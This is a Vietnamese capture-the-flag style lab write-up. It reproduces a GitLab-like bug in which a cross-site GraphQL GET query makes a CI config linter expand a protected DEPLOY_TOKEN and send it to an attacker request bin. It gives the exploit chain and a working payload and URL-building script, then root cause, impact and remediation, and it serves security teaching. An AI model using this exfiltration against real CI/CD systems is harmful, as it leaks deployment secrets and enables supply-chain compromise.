# Case 01 - Writeup

## Chuỗi khai thác

1. Recon schema: `ciConfig` là query, có hỗ trợ `include` remote.
2. Xác nhận server-side fetch: gọi `ciConfig` với `remote: http://case01-bin:8030/test`, rồi đọc `http://localhost:8030/log`.
3. Xác nhận biến được expand trước khi fetch: dùng `$SANDBOX_KEY` trên project `sandbox`.
4. Nhận ra query gửi bằng GET không cần CSRF token, trong khi mutation thì cần. Bot có session cookie của nạn nhân.
5. Dựng URL GraphQL GET cho project 1 với nội dung chứa `remote: http://case01-bin:8030/$DEPLOY_TOKEN.yaml`.
6. Đưa URL đó cho bot mở qua trang tấn công.

## Payload

Query:

```graphql
query($c: String!) {
  ciConfig(projectId: 1, dryRun: true, content: $c) {
    status
    mergedYaml
  }
}
```

Variables:

```json
{ "c": "include:\n  remote: http://case01-bin:8030/$DEPLOY_TOKEN.yaml" }
```

Dựng URL (khi dùng script):

```python
gql_url = "http://case01-app:4000/graphql?" + urlencode({
    "query": query,
    "variables": json.dumps(variables),
})
exploit_url = "http://case01-bin:8030/exploit?" + urlencode({"url": gql_url})
visit_url = "http://localhost:8031/visit?" + urlencode({"url": exploit_url})
```

Bot mở trang tấn công, bị redirect sang GraphQL GET kèm cookie của nạn nhân. Server expand `$DEPLOY_TOKEN` thành giá trị thật, rồi fetch:

```text
http://case01-bin:8030/FLAG{protected_ci_variable_exfiltrated}.yaml
```

Request bin ghi lại path đó. Đọc `http://localhost:8030/log` là thấy flag.

## Root cause

Hai giả định sai cộng lại:

- Query là read-only, nên không cần CSRF protection cho GET. Giả định này sai khi resolver có side effect.
- Remote include có thể fetch URL tùy ý, và biến bí mật được expand trước khi fetch.

## Impact

Trong case thật: một click là rò rỉ protected CI/CD variables, dẫn tới compromise hạ tầng hoặc supply chain. Không cần attacker có tài khoản trong project của nạn nhân.

## Remediation

- Không coi query là an toàn tuyệt đối. Các query có side effect ra ngoài (fetch, ghi file, gửi mail) phải cần CSRF token hoặc chỉ chấp nhận POST với origin check.
- Không resolve protected variables trong các operation read-only như lint.
- Giới hạn đích của remote include, chặn mạng nội bộ, dùng egress proxy.
- Kiểm soát chặt chẽ các biến được phép expand.

## Mapping với bản thật

| Bản thật (GitLab) | Lab |
|---|---|
| GraphQL query GET không CSRF | App nhận GET query, mutation cần CSRF khi dùng cookie |
| `ciConfig` lint YAML, resolve biến, fetch remote include | `ciConfig` cùng hành vi, rút gọn regex |
| Browser nạn nhân có session | Bot service giữ session cookie của nạn nhân |
| Webhook.site của attacker | Request bin ở port 8030 |
| Protected CI/CD variable | `DEPLOY_TOKEN` của project 1 |
